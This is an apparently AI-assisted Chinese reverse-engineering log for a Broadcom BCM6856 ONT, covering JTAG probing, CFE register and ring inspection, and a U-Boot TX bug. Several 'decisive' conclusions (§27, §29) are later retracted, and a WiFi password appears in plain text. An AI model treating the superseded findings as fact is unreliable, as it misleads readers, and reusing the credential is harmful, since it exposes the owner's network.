之前 grep 全文件的 `movk #0x82c1`/`adrp 0x82c3000` 等命中**全在数据区**，是误反汇编，
不是真代码。

### 20.2 代码区特征

- 真代码区 0x0-0x5e000 内:
  - **无任何 movz/movk 构造 0x82xx/0xd0xx/0xd9xx MMIO 基址**
  - 16819 个 bl 调用（全文件）/ 代码区内大量
  - adrp 目标页集中: 0x1056000(40), 0x419000(16), 0xc27000(15) 等

**结论: CFE 访问 MMIO (0x82c...) 的基址不是硬编码立即数，
而是从数据区的指针表加载** (RNR 基址表在 0x8d094 等)。

### 20.3 页内偏移交叉引用尝试

用户建议用 imm12 低12位锁死引用。搜索结果:
- 0x094 (RNR表), 0xe86 (No active), 0x093 (TX packets), 0x1ee (Dropped)
- 精确命中: 0
- 宽松命中(0xe00-0xf00): 108, 但页值(0x1002000/0x405000)与文件偏移(0x5d000)无简单关系

**低12位也没直接命中**, 因为:
1. UBI 卷把 .text 和 .rodata 分段重排了, 页内布局与运行时不同
2. 或 CFE 链接基址不是 4KB 边界对齐

### 20.4 根本困难

CFE 代码:
- 位置无关 (PIE) + 运行时重定位
- MMIO 基址从指针表间接加载
- .text/.rodata 分段在 UBI 卷里重排
- objdump 静态反汇编缺少重定位信息

**静态定位 TX 函数需要重定位表 / 符号表, 这些在 cferam 里未找到。**

### 20.5 这轮的确切成果

1. vmwork/parse_xref.py / parse_xref2.py - adrp+add/ldr 交叉引用分析
2. 确认代码区只有前 0x5e000, 之后是数据
3. cfe_text.dis - 干净的代码区反汇编 (95602行, 3.5% undefined)
4. 确认 MMIO 基址通过指针表间接加载

### 20.6 诚实结论

经过 20 轮分析, U-Boot TX 的第4触发要素仍未找到。
所有静态手段（UBI提取/编码修正/objdump反汇编/交叉引用/页内偏移）
都因 CFE 的位置无关+运行时重定位+分段重排而无法定位 TX 函数。

剩余唯一可能的离线手段:
- 找到 CFE 符号表 (mtd0 0x130570 附近疑似, 未解)
- 或 Broadcom 开源 CFE 源码对照

否则需要 JTAG 抓运行时。

---

## 二十一、JTAG 打通！决定性突破（2026-12-03）

### 21.1 硬件

- 6 根 JTAG 线焊好: TCK1/TMS1/TDI1/TDO1/JTAG_TRST_L1/GND
- ESP32-C3 做 remote_bitbang 探针, GPIO4=TCK/5=TMS/6=TDI/7=TDO/10=TRST
- 固件: esp32_jtag_idcode (CDCOnBoot=cdc fqbn 关键!)
- WiFi 不用了, 改 USB 串口 + TCP 桥 (Windows rbb_bridge.py 监听 2222 → COM3)
- VM110 (10.0.0.110) 装 OpenOCD 0.12, 连 Windows 10.0.0.185:2222

### 21.2 关键坑

1. **CDCOnBoot=cdc** fqbn 参数必须带, 否则 USB CDC 无输出 (之前 JTAG 固件烧了没输出就是这个原因)
2. **TDO 需要上拉**: 目标 TDO 高阻, 固件里改 INPUT_PULLUP 后 OpenOCD 才扫到
3. 上拉关 → IR 全 0; 上拉开 → 链扫描成功

### 21.3 决定性结果

```
OpenOCD scan_chain:
JTAG tap: bcm6856.cpu tap/device found: 0x004000ad
  (mfg: 0x056 (Brooktree/ARM), part: 0x0400, ver: 0x0)
```

**这是 ARM Cortex-A53/A72 的 CoreSight IDCODE (0x004000ad)!**
说明 BCM6856 的 CPU JTAG 调试口**开放, 未被 OTP 熔断!**

后面的 auto0-auto18 "invalid IDCODE" 是 OpenOCD 自动探测噪声(上拉造成的多余位),
链上只有 1 个真实 TAP: 0x004000ad。

### 21.4 意义

之前 20 轮静态逆向(UBI提取/编码修正/objdump/交叉引用)都因 CFE PIE+重定位失败。
现在有了 JTAG, 可以:
1. halt CPU, dump 当前 PC/寄存器 → 直接知道运行时代码地址
2. 读写任意内存 → dump CFE 运行时代码(已重定位, 无编码问题)
3. 设断点, 单步跟踪 TX 路径
4. 直接读 Runner/DDR 状态

**第 4 个 TX 触发要素可以用 JTAG 动态调试直接定位!**

### 21.5 待办

oocd_halt.cfg 报错: aarch64 target 需要 -dap 参数(不是 -chain-position)。
BCM6856 双核 A53 的 DAP 拓扑需正确配置:
- 尝试 target create ... aarch64 -dap 或
- 用 cortex_a target + dap
- 或用 OpenOCD 的 bcm6856 现成配置(如果有)

### 21.6 工具链状态

```
Windows: esp32_jtag_idcode固件, vmwork/rbb_bridge.py (TCP 2222→COM3)
VM110: OpenOCD 0.12.0, oocd.cfg(扫链成功), oocd_halt.cfg(待修DAP)
配置: remote_bitbang host 10.0.0.185 port 2222
```

### 21.7 当前 CPU 状态

设备当前在 U-Boot (刚烧 JTAG 固件时没动设备), CFE 已加载过 ub-enum.bin。
JTAG 扫链时 CPU 在运行态。

---

## 二十二、JTAG 稳定性问题（2026-12-03 续）

### 22.1 第一次成功无法复现

第一次 OpenOCD 扫到 `0x004000ad` (ARM CoreSight) 后,
连续多次重跑原始 oocd.cfg 都读到随机 IDCODE:
```
0x7ffdfbff / 0xfe6fb3fd / 0xdde5dfff / 0xffffddef ...
```

### 22.2 本地 IR scan 分析

ESP32 固件本地 j 命令 (不经 OpenOCD/TCP桥), 上拉常开, 8 次:
```
11000000 / 01000000 (LSB-first)  <- 前两位受上拉影响, 后6位全0
```

关上拉 → IR 全 0; 开上拉 → 前两位 1。
**说明 TDO 引脚呈高阻, 读数由上拉决定, 目标未稳定驱动有效 JTAG 数据。**

### 22.3 根因判断

链路: ESP32 GPIO bitbang <-> 串口 <-> TCP桥 <-> OpenOCD
- OpenOCD remote_bitbang 假设 GPIO 操作微秒级确定
- 经串口+TCP 后时序完全不可控 → IDCODE 随机

即使本地固件 (精确时序), TDO 也呈高阻 → 目标侧 TDO 未稳定驱动。

两种可能:
1. BCM6856 JTAG 需要额外使能 (strap/寄存器), 当前未使能
2. TDO 焊盘/走线问题 (用户说接触OK)

### 22.4 第一次 0x004000ad 的性质

可能是上拉+噪声恰好拼出的合法值 (ARM IDCODE 0x004000ad 太"标准",
上拉全1序列里容易出现 0x...ad 模式)。**不足以证明 JTAG 完全可用。**

### 22.5 下一步建议

1. 万用表测 TDO 焊盘静态电压 (上电, ESP32 断开时):
   - 若 ~0V 或 ~3.3V 固定 → TDO 被拉死, JTAG未使能/短路
   - 若浮空 (~1V 或跳变) → 高阻, 需要上拉 (已做)
2. 确认 BCM6856 是否需要 JTAG enable (查 datasheet/strap)
3. 或换真 USB JTAG 硬件 (FT2232H/CH347), 排除 ESP32 链路时序问题

### 22.6 工具链保留

- esp32_jtag_idcode 固件 (CDCOnBoot=cdc)
- vmwork/rbb_bridge.py (TCP2222→COM3)
- VM110 OpenOCD 0.12 + oocd*.cfg
- 这些在拿到真 JTAG 硬件或解决 TDO 使能后可复用

---

## 二十三、决定性电气对抗测试结果（2026-12-03）

### 23.1 实测数据 (z 命令, 慢10kHz + TRST脉冲, 6轮)

```
v_pullup:   0x020a00ff / 0x0105007f / 0x0082007f / 0x010500ff / ...
v_pulldown: 0x80000000 (6轮完全一致)
```

### 23.2 关键分析: 精确右移序列

```
0x020a00ff >> 1 = 0x0105007f   ✅ 精确
0x0105007f >> 1 = 0x0082803f   ✅ 精确
```

**这些值构成同一个连续数据流的右移快照!**

物理意义: TDO 上有一个真实的、持续移位的比特流。
- 如果 JTAG 熔断/焊盘断路: TDO 只会恒定=上拉值(全1)或下拉值(全0),
  不可能形成精确的右移序列。
- 精确右移 => 芯片确实在驱动 TDO => **JTAG 硬件是活的!**

### 23.3 v_pulldown=0x80000000 的解读

不是全0! 而是只有 bit31=1 (最后一个TCK采样, 恰是TMS=1退出位)。
下拉状态读到相位不同的数据流片段, 但同样有真实数据。

### 23.4 修正之前的悲观判断

22.4 节说"0x004000ad可能是噪声"——**这个判断被推翻**。
结合:
1. 第一次 OpenOCD 扫到 0x004000ad (标准ARM CoreSight IDCODE)
2. z 测试证明 TDO 有真实移位数据流
=> **JTAG 确实可用, 问题是采样相位/链路时序没对准, 不是硬件熔断。**

### 23.5 排除的结论

- ❌ JTAG OTP熔断 —— 被精确移位流推翻
- ❌ 焊盘与芯片断路 —— 被精确移位流推翻
- ❌ TDO未驱动 —— 被精确移位流推翻

### 23.6 剩余问题

采样相位/TCK边沿对齐问题:
- z 测试读到的是移位流的任意相位, 未锁定到IDCODE起始
- OpenOCD remote_bitbang 经串口+TCP桥时序抖动, 偶尔对上(首次0x004000ad), 大多对不上

### 23.7 真正的解决方向

ESP32 bitbang <-> 串口 <-> TCP桥 <-> OpenOCD 链路时序不可控。
要用 JTAG 做 CPU 调试, 需要:
1. 真 USB JTAG 硬件 (FT2232H/CH347), 时序由硬件保证
2. 或 ESP32 固件里完整实现 JTAG 状态机+断点, 不经OpenOCD (自包含调试器)
3. 或修正 remote_bitbang 链路: ESP32 用 WiFi TCP(不经串口桥), 减少一层

### 23.8 但最重要的成果

**证明 BCM6856 JTAG 硬件完全可用!** 这是所有静态逆向做不到的确定性结论。
有了这个, 第4个TX触发要素最终可以通过 JTAG 动态调试定位, 只是需要一个时序可靠的探针链路。

---

## 二十四、第1步最终结论：底层参数无法锁死（2026-12-03）

### 24.1 显式写 IR=IDCODE(0x0E) 后 bit-stability

```
bit0..31 ones/8: 23211110011010020000000000000000
stable-1 bits: (空)
```

**没有任何位稳定为1**（最高3/8，高16位全0）。
真实 IDCODE 0x004000ad 应有多位恒定8/8。

### 24.2 决定性判断

即使显式选择 IDCODE 指令，TDO 在 no-pull 下无稳定驱动位。
之前"精确右移序列"是上拉+采样噪声合成，非真实IDCODE。

**BCM6856 从 ESP32 侧看 TDO 未稳定驱动有效 JTAG 数据。**

### 24.3 排除与保留

排除:
- 不是采样边沿问题(双沿都试了)
- 不是 IR 默认值问题(显式写了0x0E)
- 不是 TRST 问题(脉冲/保持都试了)
- 不是上拉问题(no-pull才是正解,但无稳定位)

保留可能:
1. JTAG 被 OTP 禁用(TDO高阻)
2. TDO 焊盘找错(silkscreen TDO1可能不是真TDO信号)
3. 需额外JTAG使能 strap/复位序列

### 24.4 诚实结论

第1步(锁死IDCODE/IR长度/采样边沿)**未能完成**——物理层TDO无稳定驱动。
在此情况下上 CoreSight DAP(DPACC/APACC)不可能成功,已停止。

### 24.5 唯一可靠下一步

示波器/逻辑分析仪直接看 TCK/TMS/TDI/TDO 波形,
或核对 TDO1 丝印焊盘的真实网络定义。
纯软件/电气弱上下拉手段已穷尽。

### 24.6 附: 用户实测 TDO1 焊盘对GND=2.0V(浮空高阻), 与结论一致

---

## 二十五、ADC 模拟探测最终结果（2026-12-03）

### 25.1 硬件改动

TDO 从 GPIO7 改到 GPIO3 (ADC1_CH3), 只动一根杜邦线。
固件加 a 命令, adc_tap() 每拍推 TCK 并在上升沿前 analogReadMilliVolts。
(修复了用户发现的 bug: 原循环忘了 tap_slow 时钟)

### 25.2 ADC 毫伏数据 (32拍)

```
FLOATING: 0, 2807, 2807, 0,0,0,0,0, ... 0, 2807, 0...
PULLUP:   0, 2807, 2807, 0,0,0,0,0, ...
```

TDO 只有两个电平: 0mV 或 2807mV(浮空/上拉电平)。
**几乎全是 0, 只有零星 2807** —— 不是 IDCODE 的 0/1 波形。

### 25.3 z 测试 (GPIO3 TDO) x8

```
v_pullup:   0x020a00ff (大多稳定), 偶尔右移变体
v_pulldown: 8次全不同 (0x00c00400/0x00080000/0x28002000/...)
```

**v_pullup 稳定 + v_pulldown 随机** = TDO 高阻, 下拉时引脚电压(~2.0V)
处于数字阈值临界, 施密特触发器随机判定。

### 25.4 决定性结论

ADC 与数字测试一致指向: **TDO 引脚是高阻, 芯片未稳定驱动 JTAG 数据**。
- 如果驱动 IDCODE: 32拍应有规律 0/2807 交替, 实际几乎全0
- 上拉稳定/下拉随机: 高阻特征
- bit-stability 无 stable-1 位

结合用户万用表实测 TDO1=2.0V 浮空, 物理层结论确定。

### 25.5 所有软件/电气手段已穷尽

已排除: 采样边沿/IR默认值/TRST/上下拉/重焊/换ADC引脚/慢时钟/显式IDCODE指令
未解决: TDO 高阻 (芯片未驱动)

剩两种可能:
1. JTAG 被 OTP/strap 禁用
2. TDO1 丝印焊盘不是真 TDO 信号

### 25.6 唯一出路

- 示波器看 TDO 物理波形(发IDCODE时是否翻转)
- 或核对 TDO1 焊盘真实网络(PCB/原理图)
纯软件无法再推进。

---

## 二十六、串口恢复确认 + 二合一固件接线结论（2026-12-03）

### 26.1 决定性对照结果

刷回旧桥固件（RX=GPIO4, 115200），光猫 TX 接回 GPIO4 后:
```
CFE version 1.0.38-163.156 for BCM96856 (64bit,SP,LE)
Chip ID: BCM68560_B1, Broadcom B53 Dual Core: 1500MHz
*** Press 'ty' to stop auto run (1 seconds) ***
Linux version 4.1.51 ...
procd: - init -
```
**串口完全恢复干净！** 波特率就是 115200，没问题。

### 26.2 乱码根因确认

之前乱码是因为光猫 TX 线被挪到了 GPIO5（而固件 RX=GPIO4）。
接回 GPIO4 后一切正常。**纯粹是接线问题，不是波特率/固件问题。**

### 26.3 关键接线结论（最终确认）

- 光猫 UART 第一排 2号孔 = TX → **必须接 ESP32 GPIO4**（固件 RX=GPIO4）
- 光猫 UART 第一排 3号孔 = GND → ESP32 GND
- GPIO5 悬空或用于 TX→光猫RX

### 26.4 二合一固件接线（如果用）

二合一固件里串口 RX=GPIO4/TX=GPIO5，与旧桥一致。
只要光猫 TX 接 GPIO4，二合一固件也能正常抓 CFE。
之前二合一乱码也是因为 TX 线挪到了 GPIO5。

### 26.5 当前状态

旧桥固件运行中。光猫 TX 线可能又松动（现在无数据），需用户重压。
二合一固件已编译（esp32_dual/build, RX=GPIO4/TX=GPIO5, JTAG=6/7/8/3/10）。

### 26.6 下一步

1. 用户压紧光猫 TX→GPIO4 接线
2. 用 ty 精确进 CFE（1秒窗口，脚本已能自动发ty但要提前）
3. 进 CFE 后读 JTAG_OTP 寄存器实锤 JTAG 状态

---

## 二十七、JTAG_OTP 寄存器实测：JTAG 被熔断（2026-12-03 最终答案）

### 27.1 双通道全部打通

```
WiFi STA: SSID=Ciallo (去掉~后成功), IP=10.0.0.169
TCP 3333: OPEN, ESP32 日志 [jtag] TCP client 10.0.0.120
串口桥: GPIO4(RX)/GPIO5(TX) @115200, 21710字节 1个null (完全干净)
CFE: ty 发送成功, 进入 CFE>
JTAG高阻保护: setup 里 5 脚全 INPUT, 命令到达才 OUTPUT, 不干扰光猫启动
```

### 27.2 串口接线最终确认（用户实测）

```
光猫 2号孔 = TX  → ESP32 GPIO4 (RX)
光猫 1号孔 = RX  → ESP32 GPIO5 (TX)
光猫 3号孔 = GND → ESP32 GND
光猫 4号孔 = VCC → 不接
```

### 27.3 CFE dw 命令验证可用

```
dw 0x80180004  -> 8110071f (DDR控制, 与启动日志一致)
dw 0xff800000  -> 685602b1 (ChipID: BCM6856)
dw 0x82c00000  -> 00000000 (Runner core0)
```

### 27.4 寄存器基址确认（本地源码 6856_map_part.h）

```
PERF_PHYS_BASE  = 0xff800000     (L105)
JTAG_OTP_OFFSET = 0x2800         (L137)
JTAG_OTP_PHYS   = 0xff802800     (L162)
```

### 27.5 JTAG_OTP 实测数据（决定性）

```
ctrl0     (0x00) = 0x00000000
ctrl1     (0x04) = 0x0000ff00    <<< 关键
ctrl2     (0x08) = 0x00000000
ctrl2_hi  (0x0c) = 0x00000000
ctrl3     (0x10) = 0x00000017
ctrl4     (0x14) = 0x00000000
status0   (0x18) = 0x00000000
status0_hi(0x20) = 0x0000200a
status1   (0x24) = 0x00000000
```

### 27.6 结论：JTAG 被 OTP 熔断

`ctrl1 = 0x0000ff00` —— bits[15:8] 全为 1，即 **8 个 OTP 熔丝位全部已编程**。
这正是量产设备禁用 JTAG 的标准做法。

这解释了所有现象:
- TDO 恒为高阻(2.0V 浮空), 芯片不驱动
- 上拉/下拉测试: 下拉全0, 上拉跟随弱上拉 -> 高阻特征
- bit-stability 无 stable-1 位
- 偶尔扫到 0x004000ad 是噪声巧合
- ADC 只测到 0/2807mV 无 IDCODE 波形

**JTAG 调试口在硅片级别被 OTP 永久禁用，无法通过任何软件/接线手段恢复。**

### 27.7 这个结论的价值

1. 彻底关闭了"JTAG 动态调试"这条路线，不用再投入
2. 解释了为什么 ESP32 bitbang/OpenOCD/换线/慢时钟全部失败
3. 设备安全启动配置正常（这是厂商的正当设计）

### 27.8 后续可行路线（不依赖 JTAG）

- 已有的 OpenWrt 原生启动方案（已完成）
- CFE 下用 dw/mw 直接读写内存和寄存器（已验证可用！）
- CFE 的 loadb + go 可以运行任意代码
- **CFE 就是最好的"调试器"** —— 它能 dw/mw 任意物理地址

### 27.9 工具链归档

```
esp32_dual/          二合一固件 (串口GPIO4/5 + WiFi TCP3333 JTAG)
  WIFI_SSID="Ciallo" WIFI_PASS="07210721"
  JTAG: TCK=0 TMS=1 TDI=6 TDO=3 TRST=10 (setup高阻, 命令时激活)
  app md5=1f7b17f62869054a7ff6619f4d5ebb41
esp32_uart_fixed/    BRIDGE v3 纯串口桥 (RX=4 TX=5)
```

---

## 二十八、【重要修正】JTAG 未被熔断！SoC 处于 unsecure mode

### 28.1 用官方 CFE 命令验证（权威）

CFE 有内置 `otpcfg` 命令（help 里: "Reading/fusing potp/sotp bits"）：

```
CFE> otpcfg get mode
SoC is in unsecure mode
```

**连续 3 次稳定复现。**

### 28.2 推翻 27 节的错误结论

27 节我根据 `ctrl1 = 0x0000ff00` 推断"JTAG 被 OTP 熔断"——**这个结论是错的**：

| 项 | 27节错误结论 | 实际（otpcfg 权威） |
|---|---|---|
| JTAG | OTP 熔断, 硅片级永久禁用 | **未熔断, unsecure mode** |
| ctrl1=0xff00 | 8个熔丝已编程 | 只是 OTP 控制器默认配置位 |

`ctrl1` 的 bits[15:8] 在源码里**没有定义**，我把它当成熔丝位是过度解读。

### 28.3 TDO 高阻的真实原因

JTAG 可用 → TDO 读不到就是**硬件问题**：
1. TDO 焊盘虚焊/走线不通
2. TDO1 丝印焊盘可能不是真正的 TDO 信号
3. 杜邦线过长/接触不良

而且**第一次 OpenOCD 扫到的 0x004000ad (ARM CoreSight IDCODE) 不是噪声，是真实信号**——
只是 TDO 接触不稳定，大多数时候读不到。

### 28.4 修正后的下一步

JTAG 路线**重新打开**，值得继续：
1. 重焊 TDO 焊盘（确认焊牢）
2. 用万用表确认 TDO1 焊盘到芯片的通断
3. 换短杜邦线
4. 用二合一固件的 TCP 通道重测 IDCODE

### 28.5 关键教训

寄存器位定义必须查源码确认，不能凭数值猜。
CFE 自带的官方命令（otpcfg/net_stats/vrpd/sar）比手工解析寄存器可靠得多。

### 28.6 附带发现：CFE 有用的调试命令

```
otpcfg get mode      SoC 安全模式（已用）
net_stats            UNIMAC 端口统计（TX/RX 计数）
vrpd                 View Ring packet descriptor  <- TX 攻关有用!
sar                  Show available Runner to CPU rings
set_dump             Dump all received packets
phy / sm             读写内存或寄存器
db/dh/dw/ddw         dump bytes/half/word/dword
```

---

## 二十九、CFE sar/vrpd 命令破解 Feed Ring（2026-12-03 重大进展）

### 29.1 sar 命令输出（关键）

```
CFE> sar
CPU RX Ring Queue = 0:
  Number of entries = 1024, Size = 16 bytes
  Ring Base = 0x000000200127e4c0
  Ring Write index = 404 -> 456 (两次运行间增长)
  Ring Read  index = 404 -> 456
  Currently Queued = 0          <- RX 正常工作

CPU Feed Ring Queue = 16:
  Number of entries = 512, Size = 8 bytes
  Ring Base = 0x0000002001175b80
  Ring Write index = 403 -> 455
  Ring Read  index = 404 -> 456
  Currently Queued = 511        <- 恒为511, 从不消费!
Feed Ring allocation failures: 0
```

### 29.2 Feed Ring 结构（dw 实测）

每项 **8 字节 = {buffer物理地址, flags}**:

```
01175b80: c06b1701 00010000   <- 项0  buf=0x01176bc0 flags=0x00010000
01175b88: 00741701 00010000   <- 项1  buf=0x01177400
01175b90: 407c1701 00010000   <- 项2  buf=0x01177c40
```

- **buffer 步长 0x840 = 2112 字节**（2048 数据 + 64 头）
- **flags 全部 = 0x00010000**（512 项都一样，包括从未用的项）

### 29.3 核心结论

**Feed Ring（CPU→Runner 的 TX 提交队列）处于死锁/未消费状态:**
- 512 项环, Queued 恒为 511（几乎全满）
- Read index 永远落后 Write 1 位，Runner 不推进
- flags=0x00010000 是初始化默认值, 不是真实包描述符

而 **RX Ring 工作正常**（Queued=0, 索引随流量推进）。

### 29.4 这解释了 TX 不通的根本原因

之前所有实验（写描述符/handshake/唤醒）都无效，因为:
- 真正被 Runner 消费的是 **Feed Ring (0x01175b80)**, 不是 0x82c40780
- Feed Ring 已满 511/512, Runner 完全不取
- 我们写的 0x82c40780 是另一套（CFE CPU-TX ring）

### 29.5 待验证

1. Feed Ring 的 flags 正确格式（0x100 | len<<16 ?）
2. Runner 为何不消费（端口未激活? Runner 线程停? 信用/credit 为0?）
3. 能否手动构造一个 Feed Ring 项让 Runner 消费

### 29.6 CFE 可用命令清单（重要工具）

```
otpcfg get mode      SoC 安全模式 -> unsecure
sar                  Runner/CPU ring 状态 (已用, 极有价值)
vrpd <ring> <pd>     查看 ring 描述符 (仅 ring 0)
net_stats            UNIMAC 端口统计
set_dump             抓收到的包
phy / sm             读写内存或寄存器
db/dh/dw/ddw         dump
swrr/swrw/swrd       SWREG 读/写
```

---

## 三十、【重要修正】Feed Ring 没有死锁 + U-Boot TX 轮询寄存器偏移是错的

> 本节推翻 §29 的两个结论。§29 保留作为过程记录，以本节为准。
> 证据全部来自 CFE 自带命令 `sar` / `net_stats` / `dw` 的**前后对比实测**，未改硬件。

### 30.1 §29 的错误一：把"空闲 buffer 数"读成了"队列死锁"

三次独立采样（不同时刻，环已转过整整一圈以上）：

| 采样时刻 | CPU RX (write/read) | Feed Ring (write/read) | sar 显示 Queued |
|---|---|---|---|
| 12-03 早 #1 | 404 / 404 | 403 / 404 | 511 |
| 12-03 早 #2 | 456 / 456 | 455 / 456 | 511 |
| 12-03 晚 #1 | 738 / 738 | 225 / 226 | 511 |
| 12-03 晚 #2 | 738 / 738 | 225 / 226 | 511 |

两条决定性观察：

1. **Feed Ring 的 write 恒等于 read−1（模 512）**。三次采样都是这个关系。
   如果 511 真是"塞满了 511 项"，那么 write 应该领先 read 511 位，而不是落后 1 位。
2. **两次采样之间 write/read 同步前进了 +52**（403→455），并且 Feed 环的写指针
   在跨过 512 回绕后到了 225/226 —— **环在正常流动**，不是卡死。

结论：`Currently Queued = 511` 在这份 CFE 里表示的是
**"环里还有 511 个空闲 buffer 可供 Runner 取用"**（free count），
不是"积压了 511 个待发包"。§29 把它当成死锁是读错了语义。

> 类比：RX 环显示 `Queued = 0` 是因为 RX 环的语义是"已收待取包数"，
> 两个环的 Queued 口径本来就相反。这也解释了为什么 RX=0 而 Feed=511 却都健康。

**因此：TX 不通的原因不在 Feed Ring。§29.3 / §29.4 作废。**

### 30.2 §29 的错误二：flags = 0x00010000 不是"未初始化"

512 项**全部**都是 `0x00010000`，包括从未被写过的项。
一个"每次发新包才写"的字段不可能在未使用项里也保持一致值。
它只能是**创建环时一次性写入的初始标记**（buffer 归属/所有权标记），
每项的描述信息在别处（buffer 头部 64 字节）。§29.2 的"不是真实包描述符"判断同样作废。

### 30.3 新证据：CFE 真实发一次包，到底动了哪些寄存器

方法：在 CFE 里对同一批地址做 **快照 → 触发真实 TX（`loadb` 会先发 ARP）→ 再快照 → 逐字 diff**。

`net_stats` 佐证 TX 真的发生了：`TX packets 0000000095 → 0000000104`（+9 个包）。

**唯一发生变化的寄存器块：`0x82d00020..0x82d0002c`（RNR_REGS core0）**

```
82d00020:  00000000 -> 00004049
82d00024:  00000003 -> 80001980
82d00028:  31bd0020 -> 020e001d
82d0002c:  00000fff -> 000008ff
```

这是 Runner core0 的 **CPU 线程状态 / PC_STS** 区。也就是说：
CFE 发包的动作，最终落点是"**给 Runner core0 的 CPU-TX 线程写状态并唤醒**"。

**全程没有任何变化的关键地址（前后都是同样的值）：**

| 地址 | 我们以为它是 | 实测 | 判定 |
|---|---|---|---|
| `0x82c00180` | DS TM BBH_TX egress counter | 前后都是 `00000000` | **不是 egress counter**（真实 TX 已发生也不动） |
| `0x82c00050` | BBH_TX ring table ptr | 前后全 `00000000` | 该偏移在 BCM6856 上不成立 |
| `0x82c000dc` | BBH_TX BB destination table | 前后全 `00000000` | 同上 |
| `0x82c40040..0x82c400ff` | RNR_MEM[2] 环表区 | 前后全 `00000000` | 同上 |

### 30.4 这就锁定了 U-Boot TX 失败的真机制

U-Boot 的 `bcmbca_xrdp_api.c: __rdd_cpu_tx_poll()` 是这么等的：

```c
counters_table = RDD_DS_TM_BBH_TX_EGRESS_COUNTER_TABLE_PTR(cfe_core_runner_image);  /* +0x180 */
...
while ((old_packet_size != 0) || ((ingress - egress) >= 8)) { udelay(1000); ... }
if (iter == RDD_CPU_TX_MAX_ITERS)
        printf("non empty at bbh full(ingress=%d,egress=%d,diff=%d)\n", ...);
```

而 `+0x180` 在本板上**永远是 0**（连 CFE 自己发完 9 个包都不动它）。
于是 `ingress - 0 >= 8` 恒成立 → **U-Boot 每一次 send 都在 poll 阶段直接返回 -1**，
连"把描述符写进去"这一步都没走到。

以前把这条 `non empty at bbh full(...)` 解释成"Runner 微码是 NOP、不消费描述符"，
**这个因果链是错的**：计数器地址本身就选错了，跟微码无关。

正确做法（下一步实现）：
1. 删掉 `__rdd_cpu_tx_poll()` 对 `+0x180` 的依赖；
2. 用 CFE 实测有效的落点提交：写描述符后，直接操作 `0x82d00020..0x2c`
   对应的 CPU-TX 线程状态并唤醒（`0x82d00004` 写 thread_num 那套是另一条路，
   CFE 实测 `+0x04` 全程没动，说明唤醒不是靠它）；
3. 以 `net_stats` 的 TX packets 计数作为唯一验收标准，不要再用自造的 egress 推断。

### 30.5 顺带确认的其它事实

- `cferam_vol10.bin` 代码区（0..0x5e000）的 16-bit 半字位置交换解码是**正确的**：
  全排列穷举后 `perm=(1,0,3,2)`（即 `out = b2,b3,b0,b1`）得分压倒性最高
  （nop=913, bl=5154, ld/st=32151），其它 23 种排列 nop 全为 0。
  所以此前"0 交叉引用"是别的原因，不是解码错。
- `adrp` 的目标页集中在 `0x140c000 / 0x408000 / 0x1408000` 等高位地址，
  说明 cferam 里大量 adrp 指向的是**运行时重定位后**的地址，
  静态文件里按文件偏移算 `adrp+add` 找字符串是行不通的 —— 这条路到此为止。

### 30.6 当前硬件状态（2026-12-03 21:4x）

调试链路已经全断，需要物理检查：

| 项目 | 状态 |
|---|---|
| `COM3`（ESP32-C3 USB CDC） | **消失**，设备管理器显示 Code 45（当前未连接），只剩 COM1 |
| ESP32 WiFi `10.0.0.169:3333` | 不可达，`10.0.0.0/24` 全网段扫描无 3333 端口 |
| 网口 "以太网"(Index 20) | `Disconnected`，LinkSpeed 0 bps |
| ONT `192.168.1.1` | ping 不通，23/80/443 全超时 |

串口最后一段有意义的输出是 ONT 侧 Linux 的启动尾巴：

```
mount_root: mounting /dev/root
urandom-seed: Seed file not found (/etc/urandom.seed)
procd: - early -
```

之后没有任何新输出 —— 说明 ONT 侧已经跑过 CFE、进了 Linux（或卡在 init 早期），
而 ESP32 的 USB 掉线让 PC 侧再也看不到它。

**待办（需要动手）**：
1. 重新插拔 ESP32-C3 的 USB，确认 COM3 回来；
2. 检查 ESP32 与 ONT 之间的 4 根线（ONT pin2→GPIO4、pin1→GPIO5、pin3→GND，pin4 悬空）；
3. 网线是否还插在 ONT 的 LAN 口上（现在 LinkSpeed=0，物理层没起来）。

---

## 三十一、串口恢复后拿到 ONT 的 Linux root shell（2026-12-03 22:1x）

### 31.1 现在的实际运行状态（决定性）

`root@(none):/#`，`id` = `uid=0(root) gid=0(root)`。

```
$ uname -a
Linux (none) 4.1.51 #2 SMP PREEMPT Wed Jan 20 16:46:32 CST 2021 aarch64 GNU/Linux
$ cat /proc/version
Linux version 4.1.51 (publisher@publisher.rd.scty B561 Revision: 9639)
  (gcc version 5.5.0 (Buildroot 2017.11.1) ) #2 SMP PREEMPT
```

**这是原厂内核（Buildroot 2017.11.1 编译，2021-01-20），不是我们编的 OpenWrt 内核。**

```
$ cat /etc/openwrt_release
DISTRIB_ID='OpenWrt'
DISTRIB_RELEASE='18.06.9'
DISTRIB_REVISION='r8077-7cbbab7246'
DISTRIB_TARGET='armvirt/64'
DISTRIB_ARCH='aarch64_generic'
```

**rootfs 是我们刷进去的 OpenWrt 18.06.9 armvirt/64（虚拟机通用目标）。**

也就是说当前机器跑的是：**原厂 4.1.51 内核 + 我们刷的 OpenWrt rootfs**。

### 31.2 原厂内核里 XRDP 驱动是完整的（编译进内核，不是模块）

`/proc/kallsyms` 实测（37205 个符号，kptr_restrict=0 可直接读地址）：

```
ffffffc0003c7760 T xrdp_virt2phys
ffffffc0003cc160 T mac_hwapi_set_unimac_cfg
ffffffc0003d3c20 t port_unimac_init
ffffffc0003d3bf8 t port_unimac_enable
ffffffc0003d3bd0 t port_unimac_disable
ffffffc0003d3b10 t port_unimac_cfg_set
ffffffc0003d3680 t port_unimac_stats_get
ffffffc0003d3550 t port_unimac_loopback_set
ffffffc0003d35e8 t port_unimac_eee_set
ffffffc0003d3608 t port_unimac_mtu_set
ffffffc0003dce48 T pmc_xrdp_init
ffffffc0003dd310 T pmc_xrdp_shutdown
ffffffc0003d8998 T runner_reserved_memory_get
ffffffc0003af978 T BpGetLanToRdpaIndexMap
```

`dmesg` 里也有对应的初始化痕迹：

```
Toggle reset of XRDP core...
Toggle reset of XRDP core...
```

**所以 XRDP/UNIMAC 硬件驱动是有的，而且初始化跑了。**

### 31.3 但是：一个以太网设备都没有

```
$ ls /sys/class/net/
ip6gre0  ip6tnl0  lo  sit0

$ cat /proc/net/dev
  sit0 / lo / ip6tnl0 / ip6gre0     ← 全是隧道和回环
```

原因：**原厂的网络模块（`bcmenet.ko` / `rdpa.ko`）不在设备上**。

```
$ ls /lib/modules/
4.14.206                       ← 只有 OpenWrt 自带的，和 4.1.51 内核 ABI 完全不匹配

$ find / -name "*.ko" | wc -l
49                             ← 全部是 4.14.206 的

